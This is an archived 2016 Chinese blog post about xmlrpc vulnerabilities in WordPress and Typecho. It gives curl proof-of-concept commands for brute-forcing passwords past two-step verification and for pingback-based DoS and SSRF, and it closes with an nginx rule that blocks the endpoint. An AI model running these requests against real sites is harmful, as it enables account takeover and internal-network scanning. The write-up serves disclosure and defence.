---
title: WordPress和Typecho xmlrpc漏洞
author: virusdefender
blog_name: virusdefender's blog
blog_url: https://strcpy.me/
source_url: https://strcpy.me/index.php/archives/733
published_at: '2016-04-20'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 2016-04-20 一般大家都关注WordPress，毕竟用户量巨大，而国内的Typecho作为轻量级的博客系统就关注的人并不多。Typecho有很多借鉴WordPress的，包括兼容的xmlrpc接口，而WordPress的这个接口爆出过多个漏洞，Typecho无一幸免。
  WordPress的相关漏洞可以参考 <h...
license: 版权归原作者所有
content_hash: sha256:6dd5970738980f7cc65b3e841af8f1a9ed21366fa44bd602cc0bce38aa0a8cf1
---

> **原文标题**：WordPress和Typecho xmlrpc漏洞
> **作者 / 博客**：virusdefender（[virusdefender's blog](https://strcpy.me/)）
> **原文链接**：<https://strcpy.me/index.php/archives/733>
> **发布日期**：2016-04-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

*2016-04-20*

一般大家都关注WordPress，毕竟用户量巨大，而国内的Typecho作为轻量级的博客系统就关注的人并不多。Typecho有很多借鉴WordPress的，包括兼容的xmlrpc接口，而WordPress的这个接口爆出过多个漏洞，Typecho无一幸免。

## 账号密码爆破

WordPress的相关漏洞可以参考 <https://blog.cloudflare.com/a-look-at-the-new-wordpress-brute-force-amplification-attack/> 这个漏洞在Typecho上要危害稍微小一点，因为WordPress是有破解保护的，而这个接口可以绕过这个保护，Typecho并没有这个保护，只要暴露了后台地址就然并卵了。但是我采用了后台登录的两步验证，这个接口接口确实绕过了两步验证。

POC

```shell
curl "https://example.com/action/xmlrpc" -d '<?xml version="1.0" encoding="UTF-8"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>{USERNAME}</value></param><param><value>{PASSWORD}</value></param></params></methodCall>'
```

## Ping back造成的dos和SSRF

WordPress会尝试去访问Ping back的url，可能会造成dos问题。参考http://www.acunetix.com/blog/articles/wordpress-pingback-vulnerability/

同时，没有对url进行校验，可以用来扫描内网。

WordPress后来修补了SSRF的问题，后来被绕过，前几天刚刚重新修复，见 <http://xlab.baidu.com/wordpress/>。但是Typecho没有任何过滤。

POC

```shell
curl "https://example.com/action/xmlrpc" -d '<methodCall><methodName>pingback.ping</methodName><params><param><value><string>http://victim.com</string></value></param><param><value><string>https://example.com/index.php/archives/732/</string></value></param></params></methodCall>'
```

看到了xml，还顺手测试了一把xxe，不过暂时没有发现这个问题。解析xml时候的本地拒绝服务是存在的，Inutio XML-RPC Library的问题，有两个CVE。

## 解决方案

nginx屏蔽此url

```
if ($uri ~ ^/index.php/action/xmlrpc) {
    return 403;
}
```

---

[#安全](https://strcpy.me/tags/%E5%AE%89%E5%85%A8/)
|
微信打赏 |
转载必须注明原文链接

![微信打赏二维码](./images/01.webp)

## 欢迎评论

昵称

邮箱

评论内容

提交
